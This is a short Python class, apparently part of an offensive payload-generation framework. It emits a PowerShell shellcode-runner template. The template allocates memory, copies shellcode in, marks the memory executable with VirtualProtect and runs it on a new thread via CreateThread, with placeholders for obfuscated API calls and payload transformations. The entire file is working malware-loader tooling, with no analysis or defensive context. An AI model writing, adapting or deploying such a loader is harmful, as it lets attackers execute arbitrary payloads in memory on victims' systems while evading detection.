class shellcoderunner:
    def __init__(self, arguments):
        pass

    def imports(self) -> list[str]:
        return []

    def compilerOptions(self) -> list[str]:
        return []
    
    def codeblocks(self) -> str:
        return ''

    def template(self) -> str:
        return """
    {transformers}

    $addr = {VirtualAlloc}([IntPtr]::Zero, $shellcode.Length, 0x3000, 0x04)

    [System.Runtime.InteropServices.Marshal]::Copy($shellcode, 0, $addr, $shellcode.Length)

    $oldProtect = [uint32]0
    $result = {VirtualProtect}($addr, $shellcode.Length, 0x40, [ref]$oldProtect)

    $threadId = [uint32]0
    $hThread = {CreateThread}([IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$threadId)

    # 4. Wait for the thread to finish
    {WaitForSingleObject}($hThread, 0xFFFFFFFFl)
"""